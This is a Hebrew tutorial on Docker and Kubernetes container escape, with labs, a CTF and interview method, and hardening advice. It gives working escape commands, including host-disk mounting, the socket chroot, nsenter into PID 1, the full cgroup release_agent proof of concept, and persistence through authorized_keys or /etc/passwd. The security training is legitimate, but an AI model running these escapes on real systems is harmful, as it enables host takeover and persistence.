# Container Escape

## סקירה

קונטיינר הוא תהליך לינוקס רגיל עם תצוגה מוגבלת של המארח (host). הוא **לא** מכונה וירטואלית. **בריחה מקונטיינר** (container escape) משמעותה לצאת מהמגבלות האלה ולהגיע אל המארח, או אל המשאבים של קונטיינרים אחרים.

זה קורה בשתי דרכים:

1. **הגדרה שגויה** (הדרך הנפוצה ביותר בפער): הקונטיינר הופעל עם הגדרות שמסירות או עוקפות את הבידוד שלו. את זה נתרגל כאן.
2. **חולשת תוכנה** (CVE) ב-runtime או בליבה: נדירה ומתקדמת יותר.

לכן המיומנות הראשונה היא **לבדוק איך הקונטיינר הוגדר**.

---

## 1. מודל הבידוד

| מנגנון | מה הוא מגביל | מה נשבר אם הוא חלש |
|---|---|---|
| **Namespaces** (pid, mnt, net, user, ipc, uts, cgroup) | מה התהליך יכול *לראות* | תהליכים, מערכת קבצים או רשת של המארח הופכים גלויים |
| **cgroups** | כמה הוא יכול *לצרוך* | מגבלות המשאבים נכשלות, ומערכת הקבצים של ה-cgroup הופכת לווקטור תקיפה |
| **Capabilities** | אילו כוחות root יש לו | ל-`CAP_SYS_ADMIN`, `CAP_SYS_PTRACE` ו-`CAP_DAC_READ_SEARCH` יש כמעט הרשאות root על המארח |
| **seccomp** | אילו קריאות מערכת (syscalls) הוא יכול לבצע | קריאות מסוכנות כמו `mount`, `unshare` ו-`keyctl` הופכות נגישות |
| **AppArmor / SELinux** | מדיניות גישה לקבצים ולתהליכים | בקרת הגישה המחייבת עוקפת |
| **ליבה משותפת** | כלום: כל הקונטיינרים משתמשים באותה ליבה | כל באג בליבה הוא בריחה פוטנציאלית |

רוב הבריחות האמיתיות נובעות מ**הגדרות שגויות** (מחלקות A עד D למטה). CVE-ים בליבה וב-runtime הם השאר.

---

## 2. מחלקות הבריחה העיקריות

**A. קונטיינרים עם הרשאות מלאות (`--privileged`)**
כל ה-capabilities, בלי seccomp, וגישה להתקנים של המארח. מבפנים אפשר לבצע mount לדיסק של המארח (`/dev/sda1`) או לנצל את ה-`release_agent` של ה-cgroup. זה הממצא הנפוץ ביותר בבדיקות אמיתיות.

**B. Docker socket שמוּנט פנימה (`-v /var/run/docker.sock:/var/run/docker.sock`)**
גישה ל-socket היא root על המארח. מבקשים מה-daemon להפעיל קונטיינר חדש עם `/` מוּנט. לא צריך אקספלויט, רק את ה-API.

**C. mounts ו-namespaces מסוכנים**

- volumes מסוג `hostPath` (ב-Kubernetes) שמרכיבים את `/`, `/etc` או `/var/log`
- `--pid=host` הופך את תהליכי המארח לגלויים, ועם `ptrace` או `nsenter` אפשר להיכנס אליהם
- `--net=host` חושף שירותים מקומיים של המארח ואת כתובת ה-metadata של הענן
- `/proc/sys`, `/sys` או `core_pattern` שניתנים לכתיבה

**D. capabilities עודפים**

- `CAP_SYS_ADMIN`: mount, תעלולי cgroup
- `CAP_SYS_PTRACE` יחד עם ה-PID namespace של המארח: הזרקה לתהליכי המארח
- `CAP_DAC_READ_SEARCH`: התקפת "Shocker" משתמשת ב-`open_by_handle_at` כדי לקרוא קבצים של המארח
- `CAP_SYS_MODULE`: טעינת מודול ליבה

**E. חולשות ב-runtime ובליבה (תלוי ברמת העדכון)**

- **CVE-2019-5736**: דריסת הבינארי של runc דרך `/proc/self/exe`
- **CVE-2024-21626** ("Leaky Vessels"): file descriptor שדלף ב-runc נותן נתיב למערכת הקבצים של המארח דרך `WORKDIR`
- **CVE-2022-0847** "Dirty Pipe" ו-**CVE-2022-0185**: באגים בליבה שאפשר להגיע אליהם מתוך קונטיינר
- **CVE-2022-0492**: בריחה דרך `release_agent` של cgroup v1 גם בלי הרשאות מלאות

**F. נתיבים ברמת ה-orchestrator (Kubernetes)**
Service account tokens עם הרשאות רחבות מדי, API של ה-kubelet שחשוף בפורט 10250, ויצירת pod מורשה דרך ניצול של RBAC. אלה לרוב "בריחות" שבכלל לא נוגעות בליבה.

---

## 3. המעבדה הבטוחה שלכם

ב-Mac, **Docker Desktop מריץ את הקונטיינרים בתוך מכונת לינוקס וירטואלית נסתרת**. כשאנחנו "בורחים אל המארח", המארח הוא *אותה מכונה*, לא macOS ולא הקבצים שלכם. אפשר לשבור דברים בחופשיות. במקרה הגרוע מפעילים את Docker מחדש.

פתחו את Docker Desktop וחכו עד שסמל הלווייתן יראה "running".

> **עברו על השלבים לפי הסדר.** הריצו כל פקודה בעצמכם, בדקו את הפלט, ורק אחר כך המשיכו לקרוא. שגיאות הן שימושיות: קראו אותן.

### שלב 1: להפעיל קונטיינר

```bash
docker run --rm -it alpine:3.20 sh
```

השורה שלכם משתנה למשהו כמו `/ #`. אתם בתוך קונטיינר. הקלידו:

```bash
whoami
```

התשובה היא `root`. זה נשמע מבהיל, אבל root בתוך הקונטיינר הוא לא root על המארח כל עוד הבידוד מחזיק, והבידוד הזה הוא מה שאנחנו בודקים. הקלידו `exit` כדי לצאת.

### שלב 2: לבדוק את ההתקנים

```bash
docker run --rm -it alpine:3.20 sh
ls /dev
```

`/dev` מציג את התקני החומרה שהקונטיינר יכול לראות. קונטיינר רגיל מקבל רק קבוצה מינימלית של התקני-דמה.

תראו בערך 15 רשומות לא מזיקות כמו `null`, `random` ו-`tty`. זכרו כמה קצרה הרשימה הזאת, ואז `exit`.

### שלב 3: מצב privileged

אותה פקודה עם מילה אחת נוספת, `--privileged`:

```bash
docker run --rm -it --privileged alpine:3.20 sh
ls /dev
```

הפעם הרשימה ענקית, מאות רשומות. חפשו את `vda`, `vda1` ו-`vdb` לקראת הסוף. אלה התקני הבלוקים האמיתיים של המארח, שעכשיו גלויים בתוך הקונטיינר.

### שלב 4: להשוות את ה"מנעולים"

הריצו את זה בקונטיינר הרגיל ואחר כך בקונטיינר ה-privileged:

```bash
grep -E 'CapEff|Seccomp' /proc/self/status
```

| בדיקה | קונטיינר רגיל | קונטיינר `--privileged` | מה זה אומר |
|---|---|---|---|
| `CapEff` | `00000000a80425fb` | `000001ffffffffff` | מסכת ביטים של capabilities. ב-privileged כל הביטים דלוקים: כוחות root מלאים. |
| `Seccomp` | `2` (פילטר פעיל) | `0` (כבוי) | פילטר ה-syscalls נעלם, ולכן `mount` וקריאות מסוכנות אחרות פתוחות. |
| `/dev` | ~15 רשומות לא מזיקות | מאות, כולל `vda`, `vda1` | privileged חושף את הדיסקים הגולמיים של המארח. |

קונטיינר חלש נראה אחרת מבפנים, והבדיקה לוקחת שניות. התקני בלוקים גולמיים ב-`/dev`, `Seccomp: 0` או `CapEff` מלא, כל אחד מהם אומר שיש כנראה בריחה אפשרית.

### מעבדה A: בריחה מקונטיינר privileged

בתוך קונטיינר `--privileged`:

```bash
mkdir /mnt/host
mount /dev/vda1 /mnt/host
ls /mnt/host
```

מה בדיוק קרה:

- `--privileged` הכניס את הדיסק הגולמי של המכונה הווירטואלית (`/dev/vda1`) ל-`/dev` של הקונטיינר.
- הוא גם נתן לכם `CAP_SYS_ADMIN` וכיבה את seccomp, ולכן הקריאה ל-`mount` הותרה.
- ביצעתם mount של הדיסק של המארח לתוך הקונטיינר, כך שאפשר לקרוא ולכתוב אליו ישירות.

ב-Docker Desktop, `/dev/vda1` הוא דיסק ה*נתונים* של המכונה הווירטואלית, ולכן תראו `docker/` ו-`containerd/` במקום `etc/`. זה עדיין חמור, כי ב-`docker/` נמצאים השכבות והנפחים של כל שאר הקונטיינרים. בשרת לינוקס אמיתי, אותו טריק על דיסק השורש נותן לכם את `/etc/shadow` ומפתחות SSH.

עכשיו החלק החשוב: הריצו את אותן פקודות בקונטיינר **בלי** `--privileged`. ה-`mount` נכשל עם `Operation not permitted`. זו ההגנה שעובדת.

### מעבדה B: בריחה דרך ה-Docker socket

ה-Docker socket הוא נקודת הקצה של ה-API של ה-Docker daemon, שרץ כ-root על המארח. מי שיכול לכתוב אליו יכול להורות ל-daemon להפעיל כל קונטיינר, כולל כזה שמערכת הקבצים הראשית של המארח מוּנטת בו. ה-daemon לא מאשר כל קורא בנפרד.

הפעילו קונטיינר עם ה-socket מוּנט:

```bash
docker run --rm -it -v /var/run/docker.sock:/var/run/docker.sock alpine:3.20 sh
```

החלק `-v ... docker.sock` הוא הטעות. בדקו שהוא שם:

```bash
ls -l /var/run/docker.sock
```

אתם אמורים לראות שורה שמתחילה ב-`srw-rw----`. ה-`s` בהתחלה אומר שזה socket. הישארו בפנים, ובקשו מה-daemon קונטיינר חדש שמרכיב את כל מערכת הקבצים של המארח:

```bash
apk add --no-cache docker-cli
docker run -v /:/host --rm -it alpine chroot /host sh
```

`-v /:/host` מרכיב את כל מערכת הקבצים של המארח, ו-`chroot /host` הופך אותה לשורש שלכם. עכשיו אתם root על ה"מארח" (ב-Mac, מכונת ה-Docker הווירטואלית). לא היה כאן אקספלויט, רק ה-API.

אין CLI? דברו עם ה-API ישירות:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/containers/json
```

---

## 4. השיטה ל-CTF ולראיונות עבודה

קודם מבצעים enumeration, ואז בוחרים את הטכניקה שמתאימה למה שמצאתם. לא זורקים אקספלויטים באקראי.

### שלב 1: enumeration (בערך 60 שניות)

```bash
id; hostname                          # in a container, the hostname is often a hash
cat /proc/1/cgroup; ls -la /.dockerenv
grep -E 'CapEff|Seccomp' /proc/self/status
capsh --decode=<CapEff value>         # turns the hex into names (needs libcap)
ls /dev | head -50                    # lots of devices means privileged
ls -l /var/run/docker.sock            # is the Docker socket mounted?
mount | grep -vE 'proc|sysfs|cgroup|devpts|mqueue|tmpfs'   # suspicious host mounts
ps aux | wc -l                        # hundreds of processes means the host PID namespace
cat /sys/fs/cgroup/cgroup.controllers 2>/dev/null           # exists means cgroup v2
env; ls /var/run/secrets/kubernetes.io/serviceaccount 2>/dev/null   # Kubernetes?
```

כלים כמו **deepce.sh**, **CDK**, **amicontained** ו-**linpeas** עושים את כל זה אוטומטית. בראיון, אמרו שהייתם משתמשים בהם, אבל שאתם יודעים מה הם בודקים.

### שלב 2: להתאים את הממצא לטכניקה

**ממצא 1: ה-Docker socket מוּנט** (הניצחון הנפוץ ביותר ב-CTF)
מכוסה במעבדה B למעלה: מבקשים מה-daemon קונטיינר עם `/` מוּנט. הדגל נמצא בדרך כלל ב-`/host/root/flag.txt`.

**ממצא 2: קונטיינר privileged** (`CapEff: 000001ffffffffff`, `Seccomp: 0`)
הדיסקים של המארח גלויים ב-`/dev`, אז עושים להם mount:

```bash
fdisk -l                   # find the host disk, e.g. /dev/sda1, /dev/vda1, /dev/nvme0n1p1
mkdir /mnt/h && mount /dev/sda1 /mnt/h
ls /mnt/h/root             # host's root directory
chroot /mnt/h sh           # now you're on the host's filesystem
```

בשרת אמיתי, עושים mount לדיסק שמחזיק את `/etc`, ואז מחפשים את `etc/shadow` או מפתחות SSH ב-`root/.ssh`.

**ממצא 3: ה-PID namespace של המארח יחד עם capability חזק** (`--pid=host`, `CAP_SYS_PTRACE` או `CAP_SYS_ADMIN`)
`ps aux` מראה את `systemd`, `sshd` וכן הלאה. נכנסים ל-namespaces של PID 1:

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- sh
```

אתם עכשיו בתוך ה-namespaces של המארח: shell אמיתי על המארח. נקי ומהיר.

**ממצא 4: `CAP_SYS_ADMIN` בלי כל קבוצת ה-privileged** (תעלול ה-`release_agent` של cgroup v1)
זה ה-PoC הקלאסי של Felix Wilhelm, ושאלת ראיון נפוצה מאוד:

```bash
mkdir /tmp/cg && mount -t cgroup -o rdma cgroup /tmp/cg   # or another controller, e.g. memory
mkdir /tmp/cg/x
echo 1 > /tmp/cg/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cg/release_agent
printf '#!/bin/sh\nid > %s/out\n' "$host_path" > /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"   # the process joins the cgroup and exits
cat /out                                      # the command ran on the host
```

הרעיון: הליבה מריצה את התוכנית `release_agent` **כ-root של המארח** כשה-cgroup מתרוקן. מכוונים אותה לסקריפט שכתבתם. זה עובד רק על **cgroup v1**, ולכן במערכות מודרניות עם cgroup v2 (כולל Docker Desktop כיום) זה נכשל. עובדה טובה לזרוק בראיון.

**ממצא 5: mounts או capabilities מסוכנים**

| מה רואים | מה לנסות |
|---|---|
| `/` או `/etc` של המארח מוּנטים עם הרשאת כתיבה | להוסיף מפתח SSH שלכם ל-`/host/root/.ssh/authorized_keys`, או להוסיף משתמש root ל-`/host/etc/passwd` |
| `CAP_DAC_READ_SEARCH` | אקספלויט "Shocker" קורא כל קובץ במארח דרך `open_by_handle_at` |
| `CAP_SYS_MODULE` | לטעון מודול ליבה שמפעיל reverse shell |
| `/proc/sys/kernel/core_pattern` שניתן לכתיבה | להגדיר אותו ל-`\|/path/to/script`, ואז לקרוס תהליך; הליבה מריצה את הסקריפט על המארח |
| קיים service account token של Kubernetes | `kubectl --token=... auth can-i --list`; אם אפשר ליצור pods, יוצרים pod מורשה עם `hostPath: /` |

**ממצא 6: שום דבר לא מוגדר שגוי**
בודקים את גרסאות הליבה וה-runtime (`uname -r`, וגם `runc --version` אם זמין) ומשווים ל-CVE-ים ידועים:

- runc < 1.1.12: **CVE-2024-21626** (Leaky Vessels)
- runc < 1.0-rc6: **CVE-2019-5736**
- ליבה 5.8 עד 5.16: **CVE-2022-0847** (Dirty Pipe)

מחפשים את הגרסה המדויקת ב-Exploit-DB או ב-GitHub. ב-CTF, base image ישן כמו `FROM ubuntu:16.04` הוא בדרך כלל רמז שזה הנתיב.

### שלב 3: התשובה של דקה בראיון

> "הייתי מתחיל ב-enumeration של מה שהקונטיינר באמת יכול לעשות: capabilities, seccomp, mounts ו-namespaces. קונטיינרים חולקים את הליבה של המארח, ולכן בריחה היא בדרך כלל הגדרה שגויה: דגל privileged, Docker socket שמוּנט, PID namespace של המארח, או capability עודף כמו SYS_ADMIN. אם כל אלה נעולים, הייתי בודק את גרסאות ה-runtime והליבה מול CVE-ים ידועים כמו Leaky Vessels או Dirty Pipe. מצד ההגנה, אמצעי המניעה הם הורדת כל ה-capabilities, הרצה כמשתמש לא-root עם user namespaces, שמירה על פרופילי seccomp ו-AppArmor ברירת המחדל, אף פעם לא למנות את ה-socket, ושימוש ב-gVisor או Kata לעומסי עבודה לא מהימנים."

תשובה כזאת מראה שאתם מכירים גם את התקיפה וגם את התיקון, וזה מה שמראיינים רוצים.

---

## 5. הגנה: מה להקשיח

- אל תשתמשו ב-`--privileged`, ואל תמנטו את ה-Docker socket. העדיפו **Docker ללא root** (rootless) או **Podman**.
- הורידו הכול והוסיפו חזרה רק את מה שנחוץ: `--cap-drop=ALL`
- שמרו על פרופיל **seccomp** ברירת המחדל, והפעילו **AppArmor** או **SELinux**
- הגדירו `no-new-privileges`, השתמשו ב**מערכת קבצים ראשית לקריאה בלבד**, והריצו כ**משתמש לא-root**
- הפעילו **user namespaces**, כך ש-root בקונטיינר הוא לא root במארח
- ב-Kubernetes: אכפו **Pod Security Standards (Restricted)**, חסמו `hostPath`, והגדירו `automountServiceAccountToken: false`
- עדכנו את הליבה ואת ה-runtime. לקוד לא מהימן, השתמשו ב-**gVisor** או ב-**Kata / Firecracker**, שמבודדים עם ליבה נפרדת
- זהו אירועים עם **Falco** או **Tetragon**: חפשו mounts מתוך קונטיינרים, `nsenter`, וכתיבות ל-`release_agent`

**מעבדה C: רואים את ההגנות מנצחות.** הריצו שוב את שתי המעבדות במצב מוקשח:

```bash
docker run --rm -it --cap-drop=ALL --security-opt no-new-privileges --read-only alpine:3.20 sh
```

נסו את ה-`mount` ממעבדה A ונסו להגיע אל המארח. שום דבר לא עובד, וזו הנקודה.

---

## 6. איך מתרגלים (בחוקיות)

- ה-VM של Docker Desktop שלכם, עם המעבדות שלמעלה. הריצו קונטיינר `--privileged`, ואחר כך קונטיינר עם ה-socket מוּנט. בַּרחו מכל אחד, ואז תקנו.
- **TryHackMe**: החדרים "Docker Rodeo" ו-"Container Vulnerabilities".
- **HackTheBox**: מכונות עם התג "Docker" שיש בהן pivot דרך קונטיינר.
- **Kubernetes Goat** ו-**Bad Pods** של Bishop Fox עבור Kubernetes.
- הסעיף על קונטיינרים ב-**HackTricks**, לסיכומים מסודרים.
- קראו את הניתוחים של CVE-2019-5736 ושל CVE-2024-21626. לראות *למה* הם עבדו מלמד יותר מלהעתיק payload.

### סדר למידה מומלץ

1. Namespaces ו-cgroups ביד (`unshare`, `nsenter`, `/sys/fs/cgroup`)
2. Capabilities (`capsh`, `man capabilities`)
3. בריחות ההגדרה השגויה (B, A, C למעלה) במעבדה
4. שחזור של CVE על מכונה וירטואלית מיושנת בכוונה
5. הקשחה וזיהוי, כדי שתוכלו לדבר על שני הצדדים
